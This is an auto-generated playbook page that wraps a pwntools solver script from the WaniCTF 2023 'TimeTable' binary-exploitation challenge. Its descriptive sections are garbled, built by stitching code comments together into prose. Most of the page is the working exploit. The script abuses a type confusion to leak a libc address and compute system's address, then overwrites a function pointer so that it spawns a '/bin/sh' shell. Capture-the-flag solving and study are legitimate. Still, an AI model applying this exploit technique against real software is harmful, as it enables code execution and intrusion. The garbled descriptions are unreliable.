# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-360DC3C391A5DC31`
> Repository: wani-hackase/wanictf2023-writeup
> Original path: pwn/TimeTable/solver/solver.py
> Source: https://github.com/wani-hackase/wanictf2023-writeup/blob/39978054d5e1d7682d79daf8da2ffa1b2cf059cb/pwn/TimeTable/solver/solver.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

pc = process('./chall') pc = connect("{target_ip}", 9014) Type Confusion GE -> Major pc.interactive() Leak Libc Address

## Concept

pc = process('./chall') pc = connect("{target_ip}", 9014) Type Confusion GE -> Major pc.interactive() Leak Libc Address

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- binary_exploitation

## Tools

pwntools, gdb, file

## Phases

### analysis: Review the documented script

pc = process('./chall') pc = connect("{target_ip}", 9014) Type Confusion GE -> Major pc.interactive() Leak Libc Address

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
from os import system
from pwn import *

# pc = process('./chall')
# pc = connect("{target_ip}", 9014)
pc = process("../file/chall")

pc.sendlineafter(b": ", b"/bin/sh")
pc.sendlineafter(b": ", b"5000")
pc.sendlineafter(b": ", b"5000")
log.info("Register Done")
# Type Confusion GE -> Major
pc.sendlineafter(b">", b"1")
pc.sendlineafter(b">", b"0")
pc.sendlineafter(b">", b"2")
pc.sendlineafter(b">", b"0")
log.info("Type confusion")
# pc.interactive()

# Leak Libc Address
pc.sendlineafter(b">", b"4")
pc.sendlineafter(b">", b"WED 4")
pc.sendline(p64(0x405020))
pc.sendlineafter(b">", b"2")
pc.recvuntil(b" - ")
puts_libc = pc.recvuntil(b"\n")
print(puts_libc)
puts_libc = puts_libc[:-1]
puts_libc = u64(puts_libc.ljust(8, b"\x00"))
log.info("puts_libc: " + hex(puts_libc))
system_libc = puts_libc - 0x30170
log.info("system_libc: " + hex(system_libc))
pc.sendlineafter(b">", b"1")

# OverWrite function pointer to system
pc.sendlineafter(b">", b"4")
payload = p64(0) + p64(system_libc)
pc.sendlineafter(b">", b"WED 4")
pc.sendline(payload)
# gdb.attach(pc)
# pc.interactive()

pc.sendlineafter(b">", b"2")
pc.sendlineafter(b">", b"0")

# gdb.attach(pc)

pc.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `wani-hackase/wanictf2023-writeup`
- Path: `pwn/TimeTable/solver/solver.py`
- Commit: `39978054d5e1d7682d79daf8da2ffa1b2cf059cb`
- URL: https://github.com/wani-hackase/wanictf2023-writeup/blob/39978054d5e1d7682d79daf8da2ffa1b2cf059cb/pwn/TimeTable/solver/solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
